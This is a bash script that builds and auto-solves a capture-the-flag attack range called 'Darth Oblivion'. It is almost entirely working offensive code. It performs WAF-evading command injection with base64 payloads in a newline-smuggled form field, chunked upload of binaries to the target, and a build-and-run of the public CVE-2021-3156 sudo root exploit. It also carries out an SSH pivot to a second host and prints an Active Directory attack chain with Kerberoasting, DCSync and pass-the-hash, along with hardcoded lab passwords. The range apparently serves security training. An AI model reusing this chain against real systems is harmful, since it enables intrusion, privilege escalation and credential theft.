#!/usr/bin/env bash
# DARTH OBLIVION — Kali Linux Direct Solving Console & Environment Initializer
#
# Usage:
#   sudo ./solve_from_kali.sh                # initialize the range + print recon matrix
#   sudo ./solve_from_kali.sh --stage2       # web foothold -> real CVE-2021-3156 root -> flag 2
#   sudo ./solve_from_kali.sh --stage3       # SSHole pivot D-SRV01 -> I-SRV01 -> flag 3
#   sudo ./solve_from_kali.sh --solve        # --stage2 and --stage3
#
# --stage2/--stage3 assume the range is already up (run the script once with no flags first).
set -euo pipefail

if [ "$EUID" -ne 0 ]; then
    echo "[-] Please run as root (sudo ./solve_from_kali.sh)"
    exit 1
fi

SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
cd "${SCRIPT_DIR}"

LB_IP="${LB_IP:-10.77.111.10}"
DO_STAGE2=0
DO_STAGE3=0
DO_INIT=1

for arg in "$@"; do
    case "$arg" in
        --stage2) DO_INIT=0; DO_STAGE2=1 ;;
        --stage3) DO_INIT=0; DO_STAGE3=1 ;;
        --solve)  DO_INIT=0; DO_STAGE2=1; DO_STAGE3=1 ;;
        -h|--help)
            sed -n '2,10p' "$0" | sed 's/^# \{0,1\}//'
            exit 0
            ;;
        *) echo "[-] Unknown option: $arg (see --help)"; exit 1 ;;
    esac
done

echo "=================================================================="
echo " DARTH OBLIVION // KALI LINUX DIRECT OPERATOR CONSOLE"
echo "=================================================================="

if [ "$DO_INIT" -eq 1 ]; then
    # 1. Initialize Network Segments & nftables Firewall
    echo "[*] Initializing network segments and nftables rules..."
    bash scripts/init-network.sh "${SCRIPT_DIR}/nftables/segment-isolation.rules"

    # 2. Add DNS entries to /etc/hosts
    echo "[*] Configuring DNS mappings in /etc/hosts..."
    sed -i '/oblivion.local/d' /etc/hosts 2>/dev/null || true
    echo "10.77.111.10 oblivion.local www.oblivion.local dev.oblivion.local admin.oblivion.local" >> /etc/hosts

    # 3. Ensure Flags and Database are initialized
    echo "[*] Ensuring flags and SQLite scoring DB are generated..."
    python3 mgmt/flag-api/generate.py --db "${SCRIPT_DIR}/data/scoring.db" --out "${SCRIPT_DIR}/secrets/flags"

    # 4. Ensure containers are up
    echo "[*] Checking range container status..."
    docker compose --profile vulnerable up -d
fi

# ---------------------------------------------------------------------------
# Web RCE helpers (Stage 1 foothold: admin portal command injection)
# ---------------------------------------------------------------------------
COOKIE_JAR=""

web_login() {
    [ -n "${COOKIE_JAR}" ] && rm -f "${COOKIE_JAR}"
    COOKIE_JAR="$(mktemp)"
    curl -s -c "${COOKIE_JAR}" -H 'Host: admin.oblivion.local' \
        --data-urlencode 'login=1' \
        --data-urlencode 'username=admin' \
        --data-urlencode 'password=OblivionControl#2026' \
        "http://${LB_IP}/index.php" >/dev/null
}

# rce <command>: run a shell command as www-data on D-SRV01 via dashboard.php.
# The command is base64-wrapped so quoting/metacharacters never touch the WAF.
rce() {
    local b64
    b64="$(printf '%s' "$1" | base64 -w0)"
    curl -s -b "${COOKIE_JAR}" -H 'Host: admin.oblivion.local' \
        --data-urlencode 'diagnose=1' \
        --data-urlencode "target_host=127.0.0.1
printf '%s' '${b64}' | base64 -d | sh 2>&1" \
        "http://${LB_IP}/dashboard.php"
}

# push_file <local_file> <remote_path> <mode>
push_file() {
    local b64 chunk i out
    b64="$(base64 -w0 "$1")"
    rce "rm -f '$2.b64'" >/dev/null
    for ((i = 0; i < ${#b64}; i += 12000)); do
        chunk="${b64:i:12000}"
        rce "printf '%s' '${chunk}' >> '$2.b64'" >/dev/null
    done
    out="$(rce "base64 -d '$2.b64' > '$2' && chmod $3 '$2' && rm -f '$2.b64' && echo PUSH_OK")"
    [[ "$out" == *PUSH_OK* ]]
}

# ---------------------------------------------------------------------------
# Stage 2: CVE-2021-3156 (Baron Samedit) via the public blasty PoC
# ---------------------------------------------------------------------------
stage2() {
    # Build in a native Linux filesystem: /mnt/c (drvfs) can produce unreadable
    # artifacts under WSL, and the binaries should not pollute the repository.
    local workdir="${CVE3156_WORKDIR:-/tmp/darth-oblivion/cve-2021-3156}"
    echo ""
    echo "[*] Stage 2: building CVE-2021-3156 PoC on Kali (static trigger + NSS object)..."
    if [ ! -x "${workdir}/sudo-hax-me-a-sandwich" ] || [ ! -f "${workdir}/libnss_X/P0P_SH3LLZ_ .so.2" ]; then
        mkdir -p "$(dirname "${workdir}")"
        rm -rf "${workdir}"
        git clone --quiet https://github.com/blasty/CVE-2021-3156.git "${workdir}"
        (
            cd "${workdir}"
            make >/dev/null 2>&1 || true
            # Rebuild the trigger statically: Kali's glibc is newer than Ubuntu 20.04's.
            gcc -std=c99 -static -o sudo-hax-me-a-sandwich hax.c
        )
    fi
    ls -la "${workdir}/sudo-hax-me-a-sandwich" "${workdir}/libnss_X/P0P_SH3LLZ_ .so.2"

    echo "[*] Logging into admin.oblivion.local..."
    web_login
    if [[ "$(rce 'id -u')" != *33* ]]; then
        echo "[-] Web login / command injection failed"
        return 1
    fi

    echo "[*] Delivering PoC artifacts to D-SRV01:/tmp/.cve ..."
    rce 'rm -rf /tmp/.cve; mkdir -p /tmp/.cve/libnss_X' >/dev/null
    push_file "${workdir}/sudo-hax-me-a-sandwich" "/tmp/.cve/sudo-hax-me-a-sandwich" 755 \
        || { echo "[-] Failed to deliver trigger"; return 1; }
    push_file "${workdir}/libnss_X/P0P_SH3LLZ_ .so.2" "/tmp/.cve/libnss_X/P0P_SH3LLZ_ .so.2" 644 \
        || { echo "[-] Failed to deliver NSS object"; return 1; }

    echo "[*] Running exploit (blasty target 1) as www-data..."
    local out
    out="$(rce "cd /tmp/.cve && printf 'id -u; cat /root/flag2.txt\n' | ./sudo-hax-me-a-sandwich 1 2>&1; cd /; rm -rf /tmp/.cve")"
    local flag
    flag="$(echo "${out}" | grep -o 'RXR{[a-f0-9]\{32\}}' | head -1 || true)"
    if [ -n "${flag}" ]; then
        echo "[+] Stage 2 solved: ${flag}"
    else
        echo "[-] Stage 2 exploit failed. Raw output:"
        echo "${out}"
        return 1
    fi
}

# ---------------------------------------------------------------------------
# Stage 3: SSHole pivot (CVE-2026-123158) D-SRV01 -> I-SRV01 via script(1)
# ---------------------------------------------------------------------------
stage3() {
    echo ""
    echo "[*] Stage 3: SSHole pivot D-SRV01 -> I-SRV01 (script(1) PTY, 300-char password)..."
    web_login
    local remote_cmd out flag
    remote_cmd='
PW=$(printf "A%.0s" $(seq 1 300))
(sleep 1.2; printf "%s\n" "$PW"; sleep 1.5) | script -qec "ssh -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 -o ConnectTimeout=6 svc-backup@10.77.113.10 \"id; whoami; cat /home/svc-backup/flag3.txt\"" /dev/null
'
    out="$(rce "${remote_cmd}")"
    flag="$(echo "${out}" | grep -o 'RXR{[a-f0-9]\{32\}}' | head -1 || true)"
    if [ -n "${flag}" ]; then
        echo "[+] Stage 3 solved: ${flag}"
    else
        echo "[-] Stage 3 pivot failed. Raw output:"
        echo "${out}"
        return 1
    fi
}

[ "$DO_STAGE2" -eq 1 ] && stage2
[ "$DO_STAGE3" -eq 1 ] && stage3

if [ "$DO_INIT" -eq 1 ]; then
    echo ""
    echo "=================================================================="
    echo " LAB READY — ATTACK SURFACE & RECON MATRIX (FROM YOUR KALI SHELL)"
    echo "=================================================================="
    echo " Telemetry & Scoring UI : http://localhost:8000"
    echo " Target Perimeter Node  : 10.77.111.10 (LB-EDGE01)"
    echo " Reachable Hostnames    : http://www.oblivion.local"
    echo "                          http://dev.oblivion.local"
    echo "                          http://admin.oblivion.local"
    echo "------------------------------------------------------------------"
    echo " RECOMMENDED INITIAL OFFENSIVE RECON COMMANDS:"
    echo "   nmap -sC -sV -p 80,443 10.77.111.10"
    echo "   curl -I http://www.oblivion.local"
    echo "   curl -s http://dev.oblivion.local/robots.txt"
    echo "   curl -s 'http://dev.oblivion.local/img.php?file=%252fvar%252fbackups%252fadmin_auth.cfg' -H 'Host: dev.oblivion.local'"
    echo "   ffuf -u http://dev.oblivion.local/FUZZ -w /usr/share/wordlists/dirb/common.txt"
    echo "------------------------------------------------------------------"
    echo " AUTOMATED SOLVE HELPERS:"
    echo "   sudo ./solve_from_kali.sh --stage2   # CVE-2021-3156 -> /root/flag2.txt"
    echo "   sudo ./solve_from_kali.sh --stage3   # SSHole pivot -> /home/svc-backup/flag3.txt"
    echo "------------------------------------------------------------------"
    echo " STAGE 3 MANUAL SSHole (run from a D-SRV01 shell, script(1) PTY):"
    echo "   PW=\$(printf 'A%.0s' \$(seq 1 300))"
    echo "   (sleep 1.2; printf '%s\\n' \"\$PW\"; sleep 1.5) | script -qec \"ssh -o StrictHostKeyChecking=no \\"
    echo "     -o UserKnownHostsFile=/dev/null -o PubkeyAuthentication=no -o NumberOfPasswordPrompts=1 \\"
    echo "     svc-backup@10.77.113.10 'id; whoami; cat /home/svc-backup/flag3.txt'\" /dev/null"
    echo "   # sshpass alternative: sshpass -p \"\$PW\" ssh -o PubkeyAuthentication=no svc-backup@10.77.113.10"
    echo "------------------------------------------------------------------"
    echo " DOMAIN ATTACK CHAIN (STAGES 6-10, RUN FROM PC-SRV01 10.77.114.20):"
    echo "   # ISFW blocks Kali -> domain-net; PC-SRV01 is the only pivot into DC-SRV01."
    echo "   bloodhound-python -u domain-user -p 'OblivionMember#2026' -d oblivion.local -ns 10.77.114.10 -c All"
    echo "   impacket-GetUserSPNs oblivion.local/domain-user:OblivionMember#2026 -dc-ip 10.77.114.10 -request"
    echo "   impacket-GetNPUsers oblivion.local/ -no-pass -usersfile usernames.txt -dc-ip 10.77.114.10"
    echo "   # ACL abuse #1 (Helpdesk-L1 -> svc-backup-agent): reset password over LDAP unicodePwd"
    echo "   # ACL abuse #2 (SQL-Admins -> svc-dcsync-agent): reset password over LDAP unicodePwd"
    echo "   impacket-secretsdump -just-dc-user Administrator oblivion.local/svc-dcsync-agent:<newpw>@10.77.114.10"
    echo "   smbclient //10.77.114.10/admin\$ -U 'Administrator' --pw-nt-hash <hash>"
    echo "=================================================================="
fi
